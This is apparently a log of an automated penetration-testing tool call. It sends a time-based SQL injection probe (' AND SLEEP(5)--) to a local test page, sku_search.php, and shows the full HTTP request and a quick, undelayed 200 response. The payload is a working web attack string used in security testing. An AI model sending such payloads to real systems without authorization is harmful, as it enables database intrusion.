# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Identifier**: sqli_search_sleep_test
- **Call ID**: 3EeR9pXwThWl0egOoiunBaA7eBC

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: search=' AND SLEEP(5)--
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (282 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 29
Content-Type: application/x-www-form-urlencoded

search=%27+AND+SLEEP%285%29--
[info] remote 127.0.0.1:8081 is open
[info] dns: 200ns, connect: 250.957µs, server: 14.865325ms, total: 15.643882ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:282] saved to /home/djx/yakit-projects/temp/http-request-2309616397.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-3211973881.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 01:34:59 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
